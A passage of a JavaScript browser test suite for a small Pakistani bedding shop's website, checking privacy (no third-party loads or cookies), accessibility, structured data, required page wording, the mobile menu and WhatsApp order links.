    var tables = all('table').filter(shown).filter(function (table) {
      return table.getBoundingClientRect().width > root.clientWidth && !table.closest('.table-scroll');
    });
    check('a wide table can be scrolled sideways inside its own box', tables.length === 0, tables.map(describe).join(', '));

    /* ----- nothing from other companies, nothing stored ----- */
    var outside = [];
    all('script[src], img[src], iframe[src], source[srcset], video, audio, object, embed, link[href]').forEach(function (node) {
      if (node.tagName === 'LINK' && !/stylesheet|preload|modulepreload|prefetch|preconnect|dns-prefetch|icon|manifest/.test(node.rel)) return;
      var raw = node.getAttribute('src') || node.getAttribute('href') || node.getAttribute('data') || (node.getAttribute('srcset') || '').trim().split(/\s+/)[0];
      if (!raw) return;
      try { if (new URL(raw, location.href).origin !== location.origin) outside.push(node.tagName.toLowerCase() + ' ' + raw); } catch (error) { outside.push(raw); }
    });
    check('nothing is loaded from another company\'s server before a privacy choice', outside.length === 0, outside.join(', '));
    var fetched = performance.getEntriesByType('resource').map(function (entry) { return entry.name; }).filter(function (name) {
      try { return new URL(name).origin !== location.origin; } catch (error) { return true; }
    });
    check('the browser fetched nothing from another server', fetched.length === 0, fetched.join(', '));
    check('no cookie is set', doc.cookie === '', doc.cookie);
    check('nothing is saved in the browser', Object.keys(localStorage).length === 0, Object.keys(localStorage).join(', '));
    var session = Object.keys(sessionStorage).filter(function (key) { return key.indexOf('__') !== 0; });
    check('nothing is saved for the visit either', session.length === 0, session.join(', '));
    check('pages do not use data: pictures', images.every(function (img) { return !/^data:/.test(img.getAttribute('src') || ''); }));

    /* ----- no code written into the page itself (what the security policy relies on) ----- */
    var styled = all('[style]').filter(function (node) { return node !== root; }).map(describe);
    check('no element carries its own style attribute', styled.length === 0, styled.slice(0, 5).join(', '));
    var inlineScripts = all('script').filter(function (script) { return !script.src && !/ld\+json/.test(script.type); });
    check('no script is written into the page', inlineScripts.length === 0, inlineScripts.length + ' found');
    equal('no style block is written into the page', all('style').length, 0);
    var handlers = [];
    all('*').forEach(function (node) {
      Array.prototype.forEach.call(node.attributes, function (attribute) {
        if (/^on/i.test(attribute.name)) handlers.push(describe(node) + ' ' + attribute.name);
      });
    });
    check('no element carries an on-click style attribute', handlers.length === 0, handlers.slice(0, 5).join(', '));
    var pageScripts = all('script[src]').map(function (script) { return new URL(script.src).pathname; }).filter(function (name) { return name.indexOf('/__test/') !== 0; });
    equal('the page loads exactly its three scripts, in order', pageScripts.join(' '), '/js/data.js /js/privacy.js /js/site.js');
    check('the scripts do not hold up the page (defer)', all('script[src]').every(function (script) { return script.defer || script.async || new URL(script.src).pathname.indexOf('/__test/') === 0; }));

    /* ----- links ----- */
    var links = all('a[href]');
    var unsafeTabs = links.filter(function (link) { return link.target === '_blank' && !/\bnoopener\b/.test(link.rel); }).map(describe);
    check('every link that opens a new tab is cut off from this page (noopener)', unsafeTabs.length === 0, unsafeTabs.join(', '));
    var kinds = {};
    var strange = [];
    var external = {};
    var whatsapp = [];
    var inside = {};
    links.forEach(function (link) {
      var url;
      try { url = new URL(link.href, location.href); } catch (error) { strange.push(link.getAttribute('href')); return; }
      kinds[url.protocol] = true;
      if (/^(mailto|tel):$/.test(url.protocol)) return;
      if (!/^https?:$/.test(url.protocol)) { strange.push(link.getAttribute('href')); return; }
      if (/(^|\.)wa\.me$|^(api|web|chat)\.whatsapp\.com$/.test(url.hostname)) { whatsapp.push(link); return; }
      if (url.origin !== location.origin) { external[url.href] = link; return; }
      (inside[url.pathname] = inside[url.pathname] || {})[url.hash.slice(1)] = true;
    });
    check('links only use ordinary web addresses', strange.length === 0, strange.join(', '));
    var wrongWa = whatsapp.filter(function (link) { return !isShopLink(link.href); }).map(function (link) { return describe(link) + ' ' + link.href.slice(0, 80); });
    check('every WhatsApp link goes to the shop\'s own number and carries only the message', wrongWa.length === 0, wrongWa.join(' | '));
    check('the page has at least two ways to reach WhatsApp', whatsapp.length >= 2, whatsapp.length);
    var untagged = whatsapp.filter(function (link) { return !link.getAttribute('data-wa') || link.target !== '_blank'; }).map(describe);
    check('every WhatsApp link opens in a new tab and says where on the page it is', untagged.length === 0, untagged.join(', '));
    info.whatsappMessages = whatsapp.map(function (link) { return messageOf(link.href); }).filter(function (value, index, list) { return list.indexOf(value) === index; });
    var notSecure = Object.keys(external).filter(function (href) { return href.indexOf('https://') !== 0; });
    check('every link to another website uses https', notSecure.length === 0, notSecure.join(', '));
    info.outsideLinks = Object.keys(external);
    var newTab = Object.keys(external).filter(function (href) { return external[href].target !== '_blank'; });
    check('links to other websites open in a new tab', newTab.length === 0, newTab.join(', '));

    var dead = [];
    var paths = Object.keys(inside);
    info.insideLinks = paths.length;
    for (var i = 0; i < paths.length; i++) {
      var target = paths[i];
      var page = target === location.pathname
        ? { ok: true, redirected: false, ids: all('[id]').map(function (node) { return node.id; }) }
        : await lookUp(target);
      if (!page.ok) { dead.push(target + ' (not found)'); continue; }
      if (page.redirected) dead.push(target + ' (takes a detour: the link should end with /)');
      Object.keys(inside[target]).forEach(function (place) {
        if (place && page.ids.indexOf(decodeURIComponent(place)) < 0) dead.push(target + '#' + place + ' (no such place on that page)');
      });
    }
    check('every link inside the site leads to a page and place that exists', dead.length === 0, dead.join(' | '));
    if (!hidden && path !== '/') {
      check('the page links back to the home page and the shop', !!inside['/'] && (!!inside['/shop/'] || path === '/shop/'));
    }

    /* ----- names, labels, contrast, tap sizes, keyboard ----- */
    var nameless = all('a[href], button, input:not([type="hidden"]), select, textarea, summary').filter(shown).filter(function (node) { return !nameOf(node); }).map(describe);
    check('every link, button and form field has a name a screen reader can say', nameless.length === 0, nameless.join(', '));
    check('no element forces its own place in the keyboard order', all('[tabindex]').every(function (node) { return +node.getAttribute('tabindex') <= 0; }));

    var colours = contrastProblems();
    info.textJudged = colours.judged;
    info.textOverPictures = colours.skipped;
    check('text has enough contrast with what is behind it (WCAG AA)', colours.problems.length === 0, colours.problems.slice(0, 6).join(' | '));

    if (phone) {
      var targets = all('a[href], button, select, textarea, input:not([type="hidden"]), summary, label.chip').filter(shown).filter(function (node) {
        if (node.closest('.chip') && node.tagName === 'INPUT') return false;
        if (node.tagName === 'A' && getComputedStyle(node).display === 'inline' && node.closest('p, li, dd, address, td, figcaption')) return false;   // a link inside a sentence
        return true;
      });
      var tiny = [];
      var smallish = [];
      // The area that answers a tap can reach past the element's own box (small text links have an
      // invisible ::before for that), so it is measured by asking the browser what sits at each point.
      var tapArea = function (node) {
        var box = node.getBoundingClientRect();
        if (box.height >= 44 || box.width < 1) return box;
        node.scrollIntoView({ block: 'center', behavior: 'instant' });
        box = node.getBoundingClientRect();
        var cx = box.left + box.width / 2;
        var cy = box.top + box.height / 2;
        var mine = function (x, y) { var hit = doc.elementFromPoint(x, y); return !!hit && (hit === node || node.contains(hit)); };
        if (!mine(cx, cy)) return box;
        var up = 0, down = 0, left = 0, right = 0;
        while (up < 30 && mine(cx, box.top - up - 1)) up++;
        while (down < 30 && mine(cx, box.bottom + down)) down++;
        while (left < 30 && mine(box.left - left - 1, cy)) left++;
        while (right < 30 && mine(box.right + right, cy)) right++;
        return { width: box.width + left + right, height: box.height + up + down };
      };
      targets.forEach(function (node) {
        var box = tapArea(node);
        var note = describe(node) + ' ' + Math.round(box.width) + 'x' + Math.round(box.height);
        if (box.width < 24 || box.height < 24) tiny.push(note);
        else if (box.height < 44 && box.width < 44) smallish.push(note);
      });
      check('everything tappable is at least 24px in each direction (WCAG 2.2 AA)', tiny.length === 0, tiny.join(' | '));
      info.under44 = smallish;
    }

    var focusable = all('a[href], button, input:not([type="hidden"]), select, textarea, summary').filter(function (node) { return node.tabIndex >= 0 && shown(node) && !node.disabled; });
    var skip = doc.querySelector('.skip');
    var afterBar = focusable.filter(function (node) { return !node.closest('.consent'); });
    check('the first stop for the keyboard' + (doc.querySelector('.consent') ? ' after the privacy bar' : '') + ' is "Skip to content"', afterBar[0] === skip && !!$('main') && skip.getAttribute('href') === '#main', describe(afterBar[0]));
    if (doc.querySelector('.consent')) check('the privacy bar comes first for the keyboard', !!focusable[0].closest('.consent'), describe(focusable[0]));
    jump(0);
    await frames();
    skip.focus();
    await frames();
    check('"Skip to content" comes into view when it is reached', skip.getBoundingClientRect().top >= 0 && doc.activeElement === skip);
    skip.blur();

    // Focus rings: switch off animations so the finished look can be read straight away.
    try { doc.styleSheets[0].insertRule('*, *::before, *::after { transition: none !important; animation: none !important; }', doc.styleSheets[0].cssRules.length); } catch (error) { /* read as they are */ }
    var samples = [
      ['.site-header .brand'], ['.nav a'], ['#nav-toggle'], ['main .btn'], ['main a.link'], ['.chip input', '+span'], ['.pd__thumb'],
      ['#f-name'], ['#f-design'], ['#f-message'], ['#wa-form button'], ['summary'], ['.site-footer__legal a'], ['[data-privacy-open]'], ['.float'], ['.prose a'], ['.post__title a'],
      ['.rate__link'], ['.shopnav__list a'], ['#shop-search'], ['#range-pick'], ['#filter-colour'], ['#shop-more'], ['.pager button:not(:disabled)'], ['.product__name a'], ['.product__actions a'], ['.cover'], ['.qty__btn'], ['#qty'], ['.pd__order'], ['.pd__share-button'], ['.pd__range a'], ['.crumbs a'], ['.guide h3 a']
    ];
    var noRing = [];
    var tried = 0;
    samples.forEach(function (sample) {
      var node = all(sample[0]).filter(function (candidate) { return candidate.getClientRects().length > 0 && getComputedStyle(candidate).visibility !== 'hidden'; })[0];
      if (!node) return;
      var surface = sample[1] ? node.nextElementSibling : node;
      var look = function () { var style = getComputedStyle(surface); return [style.outlineStyle, style.outlineWidth, style.outlineColor, style.boxShadow, style.borderTopColor, style.backgroundColor].join('|'); };
      var before = look();
      node.focus();
      var style = getComputedStyle(surface);
      var ring = style.outlineStyle !== 'none' && parseFloat(style.outlineWidth) >= 2;
      tried++;
      if (!ring && look() === before) noRing.push(sample[0]);
      node.blur();
    });
    info.focusSamples = tried;
    check('whatever the keyboard lands on is clearly marked', noRing.length === 0, noRing.join(', '));
    jump(0);

    /* ----- structured data ----- */
    var blocks = all('script[type="application/ld+json"]');
    var types = [];
    var nodes = [];
    var unreadable = 0;
    blocks.forEach(function (block) {
      try {
        var data = JSON.parse(block.textContent);
        (data['@graph'] || [data]).forEach(function (node) { nodes.push(node); types.push(node['@type']); });
        if (data['@context'] !== 'https://schema.org') unreadable++;
      } catch (error) { unreadable++; }
    });
    info.structuredData = types.slice().sort();
    if (!on.live || hidden) {
      equal('no structured data until the web address is known', blocks.length, 0);
    } else {
      check('structured data can be read', unreadable === 0);
      var product = doc.querySelector('.pd[data-product]') ? byId(MZ.products, doc.querySelector('.pd[data-product]').getAttribute('data-product')) : null;
      var productPrices = product ? pricesOf(product) : [];
      var hasPrice = productPrices.length > 0;
      var crumbs = all('.crumbs a, .crumbs [aria-current]').map(text);
      var expected;
      if (path === '/') expected = ['OnlineStore', 'WebSite'];
      else if (path === '/contact/') expected = ['OnlineStore'];
      else if (path === '/shop/') expected = ['ItemList'];
      else if (product) expected = hasPrice ? ['Product'] : [];
      else if (doc.querySelector('article.article') && /^\/blog\/.+/.test(path)) expected = ['BlogPosting'];
      else expected = [];
      if (crumbs.length) expected.push('BreadcrumbList');
      equal('structured data: the kinds that belong on this page', info.structuredData.join(', '), expected.sort().join(', '));

      var banned = ['aggregateRating', 'review', 'reviews', 'ratingValue', 'reviewCount', 'openingHours', 'openingHoursSpecification', 'geo', 'priceRange', 'award', 'awards', 'availability', 'brand', 'material', 'hasCertification'];
      var foundBanned = [];
      var addresses = [];
      (function walk(value, key) {
        if (Array.isArray(value)) return value.forEach(function (item) { walk(item, key); });
        if (value && typeof value === 'object') {
          return Object.keys(value).forEach(function (name) {
            if (banned.indexOf(name) >= 0) foundBanned.push(name);
            walk(value[name], name);
          });
        }
        if (typeof value === 'string' && /^https?:\/\//.test(value) && key !== '@context') addresses.push(value);
      })(nodes, '');
      check('structured data: no ratings, reviews, opening hours, stock, brand or material claims', foundBanned.length === 0, foundBanned.join(', '));
      var foreign = addresses.filter(function (address) { return address !== SITE && address.indexOf(SITE + '/') !== 0; });
      check('structured data: every address in it belongs to the site', foreign.length === 0, foreign.join(', '));
      var pictures = addresses.filter(function (address) { return /\/images\//.test(address); });
      for (var p = 0; p < pictures.length; p++) {
        var there = await lookUp(pictures[p].slice(SITE.length));
        if (!there.ok) check('structured data: picture exists ' + pictures[p], false);
      }

      var body = text(doc.body);
      nodes.forEach(function (node) {
        var kind = node['@type'];
        if (kind === 'OnlineStore') {
          equal('structured data: shop name', node.name, 'MZ Bedding Store');
          equal('structured data: phone number is the WhatsApp number', String(node.telephone).replace(/\D/g, ''), NUMBER);
          check('structured data: the city is the one shown on the page, and no street address is claimed',
            node.address.streetAddress === undefined && body.indexOf(node.address.addressLocality) >= 0 && node.address.addressCountry === 'PK',
            JSON.stringify(node.address));
          check('structured data: the area served is the one shown on the page',
            node.areaServed && node.areaServed.name === 'Pakistan' && /all (over|of) Pakistan/.test(body), JSON.stringify(node.areaServed));
          check('structured data: the phone number is shown on the page', body.replace(/[\s+]/g, '').indexOf(NUMBER) >= 0);
          check('structured data: no map pin is claimed (the exact pin has not been confirmed)', node.hasMap === undefined);
        }
        if (kind === 'BreadcrumbList') {
          equal('structured data: breadcrumb matches the one shown', node.itemListElement.map(function (item) { return item.name; }).join(' / '), crumbs.join(' / '));
          equal('structured data: breadcrumb ends at this page', node.itemListElement[node.itemListElement.length - 1].item, SITE + path);
        }
        if (kind === 'Product') {
          equal('structured data: product name is the page heading', node.name, info.h1);
          check('structured data: the design is named, with no product number or code', ['sku', 'mpn', 'productID', 'gtin', 'model'].every(function (key) { return node[key] === undefined; }), JSON.stringify(node).slice(0, 300));
          var set = productPrices;
          var offer = node.offers;
          equal('structured data: currency', offer.priceCurrency, 'PKR');
          if (set.length === 1) equal('structured data: the one price', offer['@type'] + ' ' + offer.price, 'Offer ' + set[0]);
          else equal('structured data: lowest and highest price', offer['@type'] + ' ' + offer.lowPrice + ' ' + offer.highPrice + ' ' + offer.offerCount, 'AggregateOffer ' + Math.min.apply(null, set) + ' ' + Math.max.apply(null, set) + ' ' + set.length);
          check('structured data: the lowest price is the one shown on the page', text(doc.querySelector('.pd__price')).indexOf(rupees(Math.min.apply(null, set))) >= 0, text(doc.querySelector('.pd__price')));
        }
        if (kind === 'BlogPosting') {
          equal('structured data: article headline is the page heading', node.headline, info.h1);
          equal('structured data: article date is the date shown', node.datePublished, attr('.article time', 'datetime'));
          equal('structured data: written by the shop, not a made-up person', node.author['@type'] + ' ' + node.author.name, 'Organization MZ Bedding Store');
        }
        if (kind === 'WebSite') equal('structured data: site name', node.name, 'MZ Bedding Store');
      });
      var list = nodes.filter(function (node) { return node['@type'] === 'ItemList'; })[0];
      if (list) {
        equal('structured data: the list has every design', list.itemListElement.length, MZ.products.length);
        for (var n = 0; n < list.itemListElement.length; n++) {
          var item = list.itemListElement[n];
          var linked = await lookUp(item.url.slice(SITE.length));
          check('structured data: list entry ' + (n + 1) + ' leads to a page with that heading', linked.ok && linked.h1 === item.name, item.url + ' / ' + item.name + ' / ' + linked.h1);
        }
      }
    }

    /* ----- words that need the owner's confirmation before they may appear ----- */
    var words = text(doc.querySelector('main'));
    var risky = /(\b100 ?%|\bthread count\b|\bpure cotton\b|\bcotton\b|\bfree delivery\b|\bcash on delivery\b|\bmoney[- ]back\b|\bguarantee|\bcertif|\baward|\bbest[- ]sell|\bpremium\b|\bluxur|\bsoft\b|\bdurable\b|\bbreathable\b|\bcolou?rfast\b|\bfade\b|\bwashable\b|\bin stock\b|\bfree shipping\b|\breturn policy\b|\brefund\b|\bbeauty\b|\bcosmetic)/gi;
    var claims = [];
    var hit;
    while ((hit = risky.exec(words)) && claims.length < 30) {
      claims.push(words.slice(Math.max(0, hit.index - 60), hit.index + 70));
    }
    info.wordsToReview = claims;
    check('the store is bedding only: no beauty or cosmetics wording', !/\bbeauty\b|\bcosmetic|\bmake-?up\b|\bskin ?care\b/i.test(text(doc.body)));

    // Designs are sold by name, photo and price. A number or code beside a design is one more thing
    // for a customer to copy correctly, so none may be shown on a page or written into a message.
    var numbered = (text(doc.body) + '\n' + info.whatsappMessages.join('\n')).match(/\b(?:design|code|article|sku|model)\s*(?:no\.?|number|#)?\s*[:#]?\s*\d{3,}\b/gi) || [];
    check('designs go by name: no design number or code is shown or sent', numbered.length === 0, numbered.slice(0, 6).join(', '));
  };

  /* =====================================================================
     content: the wording the owner asked for is on the right pages
     ===================================================================== */

  tests.content = async function () {
    var path = location.pathname;
    var page = text(doc.querySelector('main'));
    var need = function (label, wanted) { check('"' + label + '"', page.indexOf(wanted || label) >= 0); };
    var button = function (label, scope) {
      return all((scope || 'main') + ' a, ' + (scope || 'main') + ' button').filter(function (node) { return text(node) === label && shown(node); });
    };

    if (path === '/') {
      equal('main heading', text(doc.querySelector('h1')), 'Beautiful Bedsheets. Royal Comfort.');
      need('Discover elegant printed bedsheet designs that transform your bedroom into a beautiful retreat.');
      check('button "Explore Collection" leads to the shop', button('Explore Collection').length >= 1 && new URL(button('Explore Collection')[0].href).pathname === '/shop/');
      check('button "Order on WhatsApp" goes to the shop\'s WhatsApp', button('Order on WhatsApp').length >= 1 && button('Order on WhatsApp').every(function (node) { return isShopLink(node.href); }));
      need('Where Comfort Meets Royal Elegance.');
      var featured = all('#collection .product[data-product]');
      var featuredIds = featured.map(function (card) { return card.getAttribute('data-product'); });
      check('the home page picks out some of the designs (four or more, none twice)', featured.length >= 4 && featuredIds.every(function (id, index) { return featuredIds.indexOf(id) === index; }), featuredIds.join(', '));
      featured.forEach(function (card) { checkCard(card, 'featured'); });
      check('a link under them leads to every design in the shop', all('#collection .more a').some(function (link) { return new URL(link.href).pathname === '/shop/' && text(link).indexOf(String(MZ.products.length)) >= 0; }));
      checkRates('.pricelist', 'home page price list');
      equal('the four steps, in order', all('.steps h3').map(text).join(' '), 'Choose your favourite design. Select your bedsheet size. Send your order through WhatsApp. Confirm your order with us.');
      need('A Small Shop. A Beautiful Vision.');
      need('Ready to Sleep in Elegance?');
      need('Sleep in Elegance.');
      need('based in Multan');
      need('all over Pakistan');
      check('the old Shorkot address is gone', !/Shorkot|Doctors Road|Mukhtar/i.test(text(doc.body)));
      need('+92 311 7464641');
      check('the four reasons to order from the shop are listed', all('.reasons li').length === 4 && all('.reasons li h3').every(function (heading) { return text(heading).length > 5; }));
      equal('three guides are listed', all('.guides .guide').length, 3);
      if (!on.priced) {
        var strayHome = strayAmounts();
        check('every price on the page is one set in the shop data (none is invented)', strayHome.length === 0, strayHome.join(', '));
      }
    }

    if (path === '/shop/') {
      equal('main heading', text(doc.querySelector('h1')), 'Discover Your Perfect Design.');
      need('Explore our collection of beautiful printed bedsheet sets.');
      var sizes = all('.sizes .size').map(function (node) { return text(node.querySelector('.size__name')) + ': ' + text(node.querySelector('.size__dims')); });
      equal('the size guide', sizes.join(' | '), 'Single (Pair): 150 \u00d7 240 cm | Double: 230 \u00d7 240 cm | King: 250 \u00d7 240 cm | Super King: 270 \u00d7 240 cm');
      var drawings = all('.sizes .size__sheet').map(function (node) { return node.getBoundingClientRect().width; });
      check('the size drawings get wider with each size', drawings.length === 4 && drawings[0] < drawings[1] && drawings[1] < drawings[2] && drawings[2] < drawings[3], drawings.map(Math.round).join(', '));
      equal('four mattress covers', all('.covers .cover').length, 4);
      check('mattress covers make no price or size claims', all('.covers .cover__ask').every(function (node) { return text(node) === (on.priced && node.closest('li') === doc.querySelector('.covers li') ? 'Rs. 1,500' : 'Ask size and price'); }), all('.covers .cover__ask').map(text).join(', '));
      check('each mattress cover asks about that cover on WhatsApp', all('.covers .cover').every(function (node, index) {
        return isShopLink(node.href) && messageOf(node.href) === MZ.messages.askIntro + ' Printed Mattress Cover - Design ' + (index + 1);
      }));
      // The list of ranges beside the designs is the shop's price list: each range with its price and its number of designs.
      var listed = all('.shopnav__list a');
      var filled = MZ.ranges.filter(function (range) { return MZ.products.some(function (product) { return product.range === range.id; }); });
      equal('the list of ranges: "All designs" first, then each range in the order of the price list', listed.map(function (link) { return link.getAttribute('href'); }).join(' '),
        ['#designs'].concat(filled.map(function (range) { return '#range-' + range.id; })).join(' '));
      equal('"All designs" says how many designs the shop has', text(listed[0]), 'All designs ' + MZ.products.length + ' designs');
      filled.forEach(function (range, index) {
        var link = listed[index + 1];
        if (!link) return;
        var count = MZ.products.filter(function (product) { return product.range === range.id; }).length;
        var name = text(link.querySelector('.shopnav__name'));
        equal('list of ranges, ' + name + ': the price is the price of its designs', text(link.querySelector('.shopnav__price')), rangeLabel(range));
        equal('list of ranges, ' + name + ': it says how many designs there are', text(link.querySelector('.shopnav__count')), count + (count === 1 ? ' design' : ' designs'));
        check('list of ranges, ' + name + ': the name is the one the price list uses', name.length > 3 && text(doc.querySelector('#range-' + range.id + ' h2')).toLowerCase().indexOf(name.toLowerCase().split(' ')[0]) === 0, name);
      });
      check('a photograph lies behind the heading, as decoration', !!doc.querySelector('.pagehero__media img[alt=""]') && shown(doc.querySelector('.pagehero__media img')));
      need(MZ.products.length + ' designs in ' + MZ.ranges.length + ' ranges');
      check('the jump links lead to the three parts of the page', ['designs', 'sizes', 'covers'].every(function (id) { return !!$(id) && !!doc.querySelector('.pagehero__jump a[href="#' + id + '"]'); }));
    }

    if (path === '/contact/') {
      equal('main heading', text(doc.querySelector('h1')), 'Send Us a Message.');
      need('WhatsApp is the quickest way to reach us. We answer every message ourselves.');
      need('+92 311 7464641');
      check('button "Open WhatsApp" goes to the shop\'s WhatsApp', button('Open WhatsApp').length === 1 && isShopLink(button('Open WhatsApp')[0].href));
      need('Multan, Pakistan');
      need('We are based in Multan and serve customers all over Pakistan.');
      check('the old Shorkot address is gone', !/Shorkot|Doctors Road|Mukhtar/i.test(text(doc.body)));
      check('no map link is offered (there is no shop address to point to)', all('a').every(function (node) { return !/google\.com\/maps|maps\.app\.goo\.gl/.test(node.href); }));
      equal('the form asks for name, design, size, quantity and message', all('#wa-form label').map(text).join(', '), 'Your name, Design, Bedsheet size, Quantity, Your message');
      var options = all('#f-design option');
      equal('the design list starts with "Not sure yet"', options.length ? text(options[0]) + '|' + options[0].value : '', 'Not sure yet|');
      var listed = options.slice(1).map(function (option) { return option.value + '=' + text(option); }).sort().join(' | ');
      equal('the design list offers every design in the shop once, by its name', listed, MZ.products.map(function (product) { return product.id + '=' + product.name; }).sort().join(' | '));
      var groups = all('#f-design optgroup');
      check('the designs are grouped by range, and each group says the price shown in the shop', groups.length === MZ.ranges.filter(function (range) { return MZ.products.some(function (product) { return product.range === range.id; }); }).length &&
        groups.every(function (group) {
          var first = byId(MZ.products, group.querySelector('option').value);
          var range = first ? rangeOf(first) : null;
          var label = group.getAttribute('label') || '';
          return !!range && all('option', group).every(function (option) { return byId(MZ.products, option.value).range === range.id; }) &&
            label.slice(-(', ' + rangeLabel(range)).length) === ', ' + rangeLabel(range);
        }), groups.map(function (group) { return group.getAttribute('label'); }).join(' | '));
      check('the form explains that the size is only for the printed sets', /The size is for the printed sets/.test(text($('f-size-help'))) && $('f-size').getAttribute('aria-describedby') === 'f-size-help');
      equal('the size list', all('#f-size option').map(text).join(' | '), 'Not sure yet | Single (Pair) - 150 \u00d7 240 cm | Double - 230 \u00d7 240 cm | King - 250 \u00d7 240 cm | Super King - 270 \u00d7 240 cm');
      check('the form does not ask for payment, card or address details', all('#wa-form input, #wa-form select, #wa-form textarea').length === 5 && !/card number|cvv|expiry|password|bank account/i.test(text($('wa-form')).replace(/do not write card, bank or ID numbers/i, '')));
      check('the form says nothing is saved or sent to the shop until WhatsApp', /Nothing is sent until you press send in WhatsApp/.test(text($('wa-form'))));
      check('the form is not sent to any server', !$('wa-form').getAttribute('action') && !$('wa-form').getAttribute('method'));
      check('questions and answers are listed', all('.faq__list details').length >= 5);
      check('there is no advertisement on the contact page', all('.ad-slot').length === 0);
    }
  };

  /* =====================================================================
     menu
     ===================================================================== */

  tests.menu = async function () {
    var toggle = $('nav-toggle');
    var nav = $('site-nav');
    var links = all('a', nav);
    var plain = links.filter(function (link) { return !link.classList.contains('btn'); });

    if (innerWidth >= 900) {
      check('wide screen: no menu button', !shown(toggle));
      equal('wide screen: the header shows the four pages', plain.filter(shown).map(text).join(', '), 'Home, Shop, Blog, Contact');
      check('wide screen: the header has a WhatsApp button', shown(doc.querySelector('.site-header__wa')) && isShopLink(doc.querySelector('.site-header__wa').href));
      var current = plain.filter(function (link) { return link.getAttribute('aria-current') === 'page'; });
      check('wide screen: the current page is marked in the menu', location.pathname === '/' ? current.length === 1 && text(current[0]) === 'Home' : current.length <= 1);
      return;
    }

    var box = toggle.getBoundingClientRect();
    check('phone: the menu button is showing and big enough to tap', shown(toggle) && box.width >= 44 && box.height >= 44, Math.round(box.width) + 'x' + Math.round(box.height));
    check('phone: the menu starts closed', !links.some(shown) && toggle.getAttribute('aria-expanded') === 'false');
    equal('phone: the button says which menu it opens', toggle.getAttribute('aria-controls'), 'site-nav');

    toggle.click();
    await frames();
    await settled(1500);   // the menu comes down from under the header
    check('phone: tapping the button opens the menu', plain.every(shown) && toggle.getAttribute('aria-expanded') === 'true');
    equal('phone: the menu lists the four pages', plain.map(text).join(', '), 'Home, Shop, Blog, Contact');
    var order = nav.querySelector('.nav__wa');
    check('phone: the menu has an Order on WhatsApp button', shown(order) && isShopLink(order.href));

    var covered = [];
    var short = [];
    for (var i = 0; i < links.length; i++) {
      links[i].scrollIntoView({ block: 'nearest', behavior: 'instant' });
      await frames();
      if (!onTop(links[i])) covered.push(describe(links[i]));
      if (links[i].getBoundingClientRect().height < 44) short.push(describe(links[i]));
    }
    check('phone: every menu link can be reached and tapped (nothing lies on top)', covered.length === 0, covered.join(', '));
    check('phone: every menu link is tall enough to tap (44px)', short.length === 0, short.join(', '));
    var bar = doc.querySelector('.consent');
    var limit = bar ? bar.getBoundingClientRect().top : innerHeight;
    check('phone: the open menu ends above the bottom of the screen' + (bar ? ' and above the privacy bar' : ''), nav.getBoundingClientRect().bottom <= limit + 1, Math.round(nav.getBoundingClientRect().bottom) + ' > ' + Math.round(limit));

    doc.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true }));
    await frames();
    check('phone: the Escape key closes the menu and returns to the button', !links.some(shown) && toggle.getAttribute('aria-expanded') === 'false' && doc.activeElement === toggle);
    toggle.click();
    await frames();
    toggle.click();
    await frames();
    check('phone: tapping the button again closes the menu', !links.some(shown) && toggle.getAttribute('aria-expanded') === 'false');
  };

  /* =====================================================================
     ordering from the shop page and from a design's own page
     ===================================================================== */

  // Rupee amounts on the page that are not a design's price in the shop data. The list should be empty,
  // so that no price can be invented. A range's price is the price of its designs, so it is covered too.
  function strayAmounts() {
    var known = {};
    MZ.products.forEach(function (product) {
      pricesOf(product).forEach(function (price) { known[price] = true; });
    });
    var words = text(doc.body);
    all('optgroup[label]').forEach(function (group) { words += ' ' + group.getAttribute('label'); });
    var stray = (words.match(/(?:Rs\.?|PKR)\s*\d[\d,]*/g) || []).filter(function (amount) { return !known[Number(amount.replace(/\D/g, ''))]; });
    return stray.concat(words.match(/\d\s*\/-/g) || []);
  }

  // One card for a design, wherever it is listed: photo, name, price and one button.
  // A design with one price is ordered straight from its card. A design that comes in sizes sends
  // the customer to its own page instead, because the size is chosen there.
  function checkCard(card, where) {
    var product = byId(MZ.products, card.getAttribute('data-product'));
    if (!check(where + ': the card is for a design in the shop data', !!product, card.getAttribute('data-product'))) return null;
    var label = where + ', ' + product.name;
    var page = '/' + product.path;
    var name = card.querySelector('.product__name a');
    var photo = card.querySelector('a.product__media');
    var order = card.querySelector('[data-order]');
    var action = card.querySelector('.product__actions a');

    check(label + ': the name and the photo lead to the design\'s own page',
      !!name && text(name) === product.name && new URL(name.href).pathname === page &&
      !!photo && new URL(photo.href).pathname === page && !!photo.querySelector('img[alt]:not([alt=""])'), name ? text(name) + ' ' + name.href : 'no name link');
    equal(label + ': the price', text(card.querySelector('[data-price]')), priceLabel(product, null));
    check(label + ': the card has no size buttons or boxes to fill in', all('.chip, input, select', card).length === 0);
    if (product.sized) {
      check(label + ': it comes in sizes, so its button leads to its page to choose one',
        !order && !!action && text(action) === 'Choose size' && new URL(action.href).pathname === page && (action.getAttribute('aria-label') || '') === 'Choose a size for ' + product.name, action ? text(action) : 'no button');
    } else {
      check(label + ': its button orders it on the shop\'s WhatsApp', !!order && order === action && isShopLink(order.href) && order.getAttribute('data-wa') === 'shop-card', order ? order.href.slice(0, 90) : 'no order link');
      if (order) {
        equal(label + ': order message', messageOf(order.href), orderText(product, null, { url: pageAddress(product) }));
        equal(label + ': the button says what it orders, for screen readers', order.getAttribute('aria-label'), 'Order ' + product.name + ' on WhatsApp');
      }
    }
    if (action) {
      var tap = action.getBoundingClientRect();
      check(label + ': the button is big enough to tap (44px high)', tap.height >= 44 && tap.width >= 44, Math.round(tap.width) + 'x' + Math.round(tap.height));
    }
    return product;
  }

  // The price list: one line for each range, with the price of its designs and how many there are.
  // Each line leads to that range in the shop.
  function checkRates(scope, label) {
    var rates = all(scope + ' .rate');
    var withDesigns = MZ.ranges.filter(function (range) { return MZ.products.some(function (product) { return product.range === range.id; }); });
    equal(label + ': one line for each range', rates.length, MZ.ranges.length);
    rates.forEach(function (rate, index) {
      var range = MZ.ranges[index];
      var link = rate.querySelector('a.rate__link');
      if (!range || !link) { check(label + ': line ' + (index + 1) + ' is a link to a range', false); return; }
      var count = MZ.products.filter(function (product) { return product.range === range.id; }).length;
      var name = text(rate.querySelector('.rate__name'));
      var note = text(rate.querySelector('.rate__note'));
      var url = new URL(link.href);
      equal(label + ', ' + name + ': the price is the price of its designs', text(rate.querySelector('.rate__price')), rangeLabel(range));
      check(label + ', ' + name + ': it says how many designs there are', note.indexOf(count === 1 ? '1 design' : count + ' designs') === 0, note);
